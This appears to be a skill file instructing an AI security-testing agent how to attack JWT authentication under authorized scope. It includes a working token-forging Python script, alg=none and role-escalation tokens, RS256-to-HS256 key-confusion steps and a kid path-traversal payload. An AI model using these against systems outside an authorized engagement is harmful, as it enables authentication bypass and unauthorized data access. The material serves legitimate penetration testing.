---
name: attack-jwt
description: "Invoke this skill for authorized testing of JWT-based authentication: alg=none, HS256 key confusion, weak signing keys, kid/jku header injection, claim tampering, and expired-token acceptance. Produces tampered tokens, verifies the unauthorized effect against a baseline request, and binds baseline/proof traffic before reporting a finding."
license: AGPL-3.0-only
compatibility: "ARTEX adapted from CyberStrike"
---

> **ARTEX adaptation notice.** Adapted from CyberStrike's skill `attack-jwt`
> (`.cyberstrike/skill/attack-jwt/SKILL.md`, upstream commit `3687711a904bc931c1bdd8fe50c456c1133db1fd`).
> Source: https://github.com/CyberStrikeus/CyberStrike (AGPL-3.0-only;
> Copyright (C) 2026 Cyberstrike <https://cyberstrike.io/>). Changes: frontmatter reduced to
> fields ARTEX parses; CyberStrike-only helper commands replaced with Python/curl steps that work
> in the ARTEX executor image; ARTEX scope, evidence and coverage rules added.
> See `../ATTRIBUTION-cyberstrike.md`.
>
> **ARTEX operating rules (override the source where they conflict)**
> - Stay inside the task's authorized scope and declared targets. Route requests through the task's
>   recording proxy/egress controls; respect the noise profile, impact budget and approval gates.
> - A lead is not a finding. Report only reproduced impact, bound to real recorded traffic
>   (`traffic_refs` with `baseline` and `proof` roles) and verbatim `evidence_quotes`;
>   `prove_goal` fails closed without verified evidence.
> - Keep tests bounded and non-destructive: use your own test accounts and objects; never modify or
>   delete another user's data. For state-changing requests, prefer a read-only proof of the same
>   authorization boundary (e.g. admin-only GET) unless a reversible write on a test object is needed.
> - If a command or tool fails for an environmental reason (missing binary, blocked egress, TLS),
>   call `ask_operator` with one exact command rather than guessing around the sandbox.

# JWT Token Attack (ARTEX adaptation)

## Objective

Test whether the target's JWT verification can be bypassed to reach data or actions the token's
subject is not authorized to use. A malformed token that is rejected is a negative result; a
decoded token is not a finding. The finding is **unauthorized access proven by a server response**.

## Prerequisites and baseline

1. Capture at least one normal authenticated request in the task traffic store (browser extension,
   shared browser, or `curl` through the worker proxy). Find it with `traffic_search` and inspect it
   with `traffic_get`; save its traffic ID as the **baseline** candidate.
2. Record the token location and the identity's expected permissions (normal user vs admin).
   Note the authorization boundary you are testing (endpoint, role, object).
3. If you use task credentials, keep them in the task credential store (`listTaskCredentials` /
   `saveTaskCredential` when bound) and never echo full tokens into facts or reports.

## Phase 1: Decode and analyze

Write a small stdlib-only forge helper in the worker workspace. It works without external JWT
packages:

```bash
cat > /tmp/jwt_forge.py <<'PY'
import argparse, base64, hashlib, hmac, json

def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def b64d(text: str) -> bytes:
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))

def pairs(items):
    out = {}
    for item in items or []:
        k, sep, v = item.partition("=")
        if not sep:
            raise SystemExit(f"expected key=value, got {item!r}")
        try:
            out[k] = json.loads(v)       # keeps numbers/bools as JSON types
        except json.JSONDecodeError:
            out[k] = v
    return out

ap = argparse.ArgumentParser()
ap.add_argument("token")
ap.add_argument("--header", action="append", default=[])
ap.add_argument("--claim", action="append", default=[])
ap.add_argument("--alg")
ap.add_argument("--key")
ap.add_argument("--key-file")
ap.add_argument("--decode", action="store_true")
args = ap.parse_args()

h, p, s = args.token.split(".")
header, payload = json.loads(b64d(h)), json.loads(b64d(p))
if args.decode:
    print(json.dumps({"header": header, "payload": payload, "signature_len": len(s)}, indent=2))
    raise SystemExit(0)
header.update(pairs(args.header))
payload.update(pairs(args.claim))
if args.alg:
    header["alg"] = args.alg
alg = header.get("alg", "none")
nh = b64u(json.dumps(header, separators=(",", ":")).encode())
np = b64u(json.dumps(payload, separators=(",", ":")).encode())
msg = f"{nh}.{np}".encode()
if alg == "none":
    sig = ""
elif alg == "HS256":
    if args.key_file:
        key = open(args.key_file, "rb").read()
    elif args.key is not None:
        key = args.key.encode()
    else:
        raise SystemExit("HS256 needs --key or --key-file (empty key: --key '')")
    sig = b64u(hmac.new(key, msg, hashlib.sha256).digest())
else:
    raise SystemExit(f"unsupported alg {alg}; for asymmetric algorithms sign with the real key using your tooling")
print(f"{nh}.{np}.{sig}")
PY

python3 /tmp/jwt_forge.py "$TOKEN" --decode
```

Check:

- Algorithm (`alg`): `RS256`, `HS256`, `ES256`, `none`, or a custom value.
- Claims: `role`, `is_admin`, `admin`, `sub`, `email`, `tenant`, `exp`, `nbf`, `aud`, `iss`.
- Header parameters: `kid`, `jku`, `x5u`, `jwk`, `typ`.
- Verify the server actually consumes this token (baseline request returns 200/expected data).

## Phase 2: Algorithm and claim attacks

Test one change at a time, keeping the baseline request as the control.

```bash
# alg=none with original claims
python3 /tmp/jwt_forge.py "$TOKEN" --alg none > /tmp/token_none.txt

# alg=none plus role escalation (use the claim name you observed)
python3 /tmp/jwt_forge.py "$TOKEN" --alg none --claim role=admin --claim is_admin=true > /tmp/token_admin.txt

# sub / user-id swap (only to another account you own or are authorized to target)
python3 /tmp/jwt_forge.py "$TOKEN" --alg none --claim sub=1 > /tmp/token_sub.txt

# Weak HS256 secret check (try a short authorized wordlist; never brute-force production)
python3 /tmp/jwt_forge.py "$TOKEN" --alg HS256 --key "secret" --claim role=admin > /tmp/token_hs256.txt
```

Send the tampered token to an endpoint that proves the effect (prefer an admin-only or
other-user-data read). Use the same URL, headers and body as the baseline except the token:

```bash
curl -s -H "Authorization: Bearer $(cat /tmp/token_admin.txt)" https://TARGET/api/admin/users
```

Use the response facts, not the HTTP status alone: a 200 serving the login page, empty body, or
the same error as baseline is not proof. Compare with `traffic_get` or `diff_identity` once both
requests are recorded.

## Phase 3: RS256 to HS256 key confusion

If the server verifies RS256 tokens, test whether it also accepts an HS256 token signed with the
**exact public-key bytes** (PEM) as the HMAC secret.

```bash
# Discover the key source
curl -s https://TARGET/.well-known/openid-configuration
curl -s https://TARGET/.well-known/jwks.json > /tmp/jwks.json
```

If you only have a JWKS RSA key, convert it to PEM locally and use it as the HMAC secret:

```bash
python3 - <<'PY'
import base64, json
from pathlib import Path
jwk = json.load(open("/tmp/jwks.json"))["keys"][0]
assert jwk.get("kty") == "RSA", "pick the RSA signing key from the JWKS"
def b64u(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
def der_len(n):
    raw = n.to_bytes(max(1, (n.bit_length() + 7) // 8), "big")
    if n < 128: return bytes([n])
    return bytes([0x80 | len(raw)]) + raw
def tlv(tag, val): return bytes([tag]) + der_len(len(val)) + val
def integer(raw):
    raw = raw.lstrip(b"\x00") or b"\x00"
    if raw[0] & 0x80: raw = b"\x00" + raw
    return tlv(0x02, raw)
n = int.from_bytes(b64u(jwk["n"]), "big"); e = int.from_bytes(b64u(jwk["e"]), "big")
rsa_pub = tlv(0x30, integer(n) + integer(e))
alg = tlv(0x30, tlv(0x06, bytes.fromhex("2a864886f70d010101")) + b"\x05\x00")
spki = tlv(0x30, alg + tlv(0x03, b"\x00" + rsa_pub))
body = base64.b64encode(spki).decode()
pem = "-----BEGIN PUBLIC KEY-----\n" + "\n".join(body[i:i+64] for i in range(0, len(body), 64)) + "\n-----END PUBLIC KEY-----\n"
Path("/tmp/public.pem").write_text(pem)
print("wrote /tmp/public.pem")
PY

python3 /tmp/jwt_forge.py "$TOKEN" --alg HS256 --key-file /tmp/public.pem --claim role=admin > /tmp/token_hs256_confusion.txt
```

Then test `/tmp/token_hs256_confusion.txt` exactly as in Phase 2. Some libraries require the
full PEM including the trailing newline; others use the raw DER — if one form fails, try the other
only after confirming the server advertises RS256.

## Phase 4: kid / header injection

`kid` may be used to look up a key file. Test path traversal to a known-empty file so an
attacker-supplied empty secret signs the token:

```bash
python3 /tmp/jwt_forge.py "$TOKEN" \
  --header "kid=../../../../../../dev/null" \
  --alg HS256 --key "" \
  --claim role=admin > /tmp/token_kid.txt
```

Other bounded variants: `kid` pointing at `/proc/sys/kernel/hostname` or another readable file
whose contents you can obtain; `jku` / `x5u` pointing to a URL you control only if the relevant
outbound callback host is authorized and reachable (use `dnslog` for a callback address, never a
public third-party service). Do not fetch arbitrary internal files that are outside scope.

## Phase 5: Verify impact

Send the tampered token to a concrete target and capture the result through the task's recording
path (`curl` inherits the worker proxy environment; browser traffic is captured by the extension):

```bash
curl -s -H "Authorization: Bearer $(cat /tmp/token_admin.txt)" https://TARGET/api/admin/users
curl -s -H "Authorization: Bearer $(cat /tmp/token_admin.txt)" https://TARGET/api/me
```

Then use `traffic_search` (host + URL/path) to find the baseline and tampered exchanges, and
compare them:

```json
{"baseline_id": "<baseline traffic id>", "comparison_id": "<tampered-token traffic id>"}
```

Call `diff_identity` with that JSON when the two exchanges differ only in credentials. It reports
status/body facts and `limitations`; it never assigns a verdict. For token-tampering evidence where
the tampered request did not use a different account, `traffic_get` plus the response fields is
often clearer.

## What constitutes a finding

| Attack | Severity | Proof needed |
|--------|----------|--------------|
| `alg=none` accepted, auth bypass | Critical | Server accepts an unsigned token for a request that required auth and returns protected data/action |
| Role escalation via claim tampering | Critical | Same token identity, elevated role, admin-only data or action returned |
| RS256 -> HS256 key confusion | Critical | Server accepts HS256 token signed with the public key and serves protected data |
| Weak signing key (crackable) | High | Recovered key plus a forged token accepted by the server for a protected resource |
| `kid` path/SQL injection | Critical | Injected `kid` changes key lookup and yields an accepted forged token with protected access |
| Expired token accepted | Medium | Expired token accepted for protected access; show `exp` in the past and the protected response |

Severity is provisional until you see the actual impact. A token rejected with 401/403 or a
response identical to baseline is a negative result, not a finding.

## Evidence requirements (ARTEX)

1. **Baseline traffic**: the normal authenticated request/response (record its traffic ID).
2. **Proof traffic**: the tampered-token request/response showing protected data or action.
   Both must be real captures from this task; obtain IDs with `traffic_search` and inspect with
   `traffic_get`.
3. **Report**: call `report_finding` with `vulnclass` (e.g. `jwt`), the reproduced impact,
   and `traffic_refs` in order:
   `[{"traffic_id": "<baseline>", "role": "baseline", "note": "..."},
     {"traffic_id": "<proof>", "role": "proof", "note": "..."}]`.
   Add exact `evidence_quotes` copied from the bound proof response (not from memory) when you
   call `update_finding_report`; the server checks them verbatim.
4. **Coverage**: call `record_coverage` with `risk_area: "jwt"`, the tested surface/actor, and
   outcome `reported` or `no_issue_found` (with the traffic/fact evidence ID). Do not mark a class
   as clean without a real test.

## Tools available in ARTEX

- Python 3 stdlib (`base64`, `hmac`, `hashlib`, `json`) via `Bash` for token decode/forge.
- `curl` (routed through the task recording proxy) for sending requests.
- `traffic_search`, `traffic_get`, `traffic_blob`, `diff_identity` to inspect and compare captures.
- `record_fact`, `record_coverage`, `report_finding`, `bind_finding_traffic`, `update_finding_report`.
- `dnslog` (operator-configured) if an out-of-band callback host is genuinely needed.
- If `jwt_tool` or `hashcat` happen to be present in the image, they may accelerate cracking or
  ALG checks, but the finding still requires bound server responses.

## References

- [PortSwigger: JWT Attacks](https://portswigger.net/web-security/jwt)
- [RFC 7519 - JSON Web Token](https://tools.ietf.org/html/rfc7519)
- [OWASP WSTG: Testing for JSON Web Token](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/10-Testing_JSON_Web_Tokens)
